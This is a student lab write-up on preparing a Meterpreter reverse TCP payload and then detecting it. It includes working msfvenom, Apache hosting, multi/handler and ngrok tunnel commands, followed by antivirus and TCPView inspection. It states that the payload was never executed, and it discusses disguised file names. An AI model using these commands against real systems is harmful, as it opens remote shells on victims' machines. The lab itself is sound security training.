# Reverse TCP Payload Preparation and Detection Lab

Author: Gresa Hisa

## Overview

This lab explored payload generation, local HTTP hosting, listener configuration, file inspection, antivirus detection, and process-level network observation.

The source notes explicitly state that the payload was not executed. The ngrok tunnel failed. No reverse connection or compromised Windows session was documented. This is a preparation and detection exercise, not ransomware analysis or a completed intrusion chain.

> Reconstructed from the supplied report and command document. Original screenshots and full outputs were not supplied. No fresh execution or external connections were performed.

## Environment

| Component | Recorded value |
|---|---|
| Preparation machine | Kali Linux |
| Kali IP | `10.0.2.15` |
| Payload | Windows Meterpreter reverse TCP |
| Listener port | `4444` |
| Artifact | `payload.exe` |
| Other tools | Apache, ngrok, VirusTotal, TCPView |

The private address requires suitable VM networking to be reachable. Listener startup alone does not verify that another machine can connect.

## 1. Payload Generation

Recorded command:

```bash
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=10.0.2.15 LPORT=4444 -f exe -o payload.exe
```

The notes report a generated executable. Artifact creation does not establish execution, successful connectivity, evasion, or access to a target.

## 2. Local HTTP Hosting

```bash
sudo mv payload.exe /var/www/html/
sudo service apache2 start
```

Recorded location:

```text
http://10.0.2.15/payload.exe
```

The report states that the file was hosted, but retains no HTTP response or successful remote download. Calling this secure hosting would be unsupported: the example uses HTTP and documents no access restrictions.

## 3. Handler Configuration

```text
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.0.2.15
set LPORT 4444
run
```

The handler reportedly started listening. No incoming session was recorded.

## 4. Failed Tunnel Attempt

```bash
ngrok config add-authtoken <YOUR_TOKEN>
ngrok tcp 4444
```

Recorded error:

```text
You must add a credit or debit card before you can use TCP endpoints
on a free account.
ERR_NGROK_8013
```

This is a historical lab error, not a statement about the provider's current policy. No public TCP endpoint was established and no successful tunnel-based callback was demonstrated.

## 5. Artifact Inspection

The command document lists:

```bash
sha256sum /var/www/html/payload.exe
file /var/www/html/payload.exe
strings /var/www/html/payload.exe | less
xxd /var/www/html/payload.exe | head
```

| Tool | Purpose |
|---|---|
| sha256sum | Identify exact file bytes |
| file | Inspect apparent format |
| strings | Surface printable content |
| xxd | Inspect bytes in hexadecimal |

Full outputs for file, strings, and xxd were not retained.

### Recorded SHA-256

The source gives this value:

```text
39cca06f793fc3feff1ea64fbd7dddf4b981f69dae5e306efb499e7a6a76c2aa
```

This is a complete 64-character hexadecimal value, as expected for SHA-256. It is preserved as reported; the original executable was not supplied to independently verify that the digest matches its bytes.

## 6. Antivirus Detection

The report records **59 of 72 vendors** flagging the artifact, with labels referencing Meterpreter, Metasploit, backdoors, and Trojans.

The reported hash provides a reference for the artifact, but no retained analysis link, screenshot, or executable was supplied to independently verify the vendor result. Detection labels do not establish observed runtime behavior, and a detection ratio is not a universal protection score.

## 7. TCPView Observation

The report describes observing legitimate Windows processes, listening/established states, addresses, and newly appearing entries.

Since the payload was not executed, there was no observed payload connection. The proposed pattern below was theoretical:

```text
payload.exe -> 10.0.2.15:4444
```

Connection direction alone does not prove malicious intent; process provenance, destination context, and other evidence matter.

## 8. File Disguise Discussion

The assignment also discussed misleading filenames and icons. This remained theoretical. It did not demonstrate delivery, user execution, or bypass of a security control. The defensive lesson is to inspect actual file type and provenance rather than trusting a name or icon.

## Completion Status

| Stage | Status supported by notes |
|---|---|
| Payload generation | Reported completed |
| Apache directory placement | Reported completed |
| Remote download | Not evidenced |
| Handler startup | Reported completed |
| ngrok TCP tunnel | Failed |
| Antivirus review | Result reported; artifact linkage incomplete |
| TCPView baseline inspection | Reported completed |
| Payload execution | Explicitly not performed |
| Target session | Not demonstrated |
| Ransomware testing | Not performed |

## Lessons Learned

- Artifacts, listeners, and successful sessions are separate milestones.
- VM networking must be understood before claiming callback connectivity.
- Static inspection, antivirus detection, and dynamic analysis answer different questions.
- Complete hashes and retained references make results traceable.
- An incomplete exercise remains useful when failures and limitations are documented accurately.

## Conclusion

The project provided practice with preparation and detection tools. Its supported contribution is the workflow, failed-tunnel observation, and distinction between completed preparation and unperformed execution.

---

<div align="center">

**Author | Gresa Hisa**

</div>
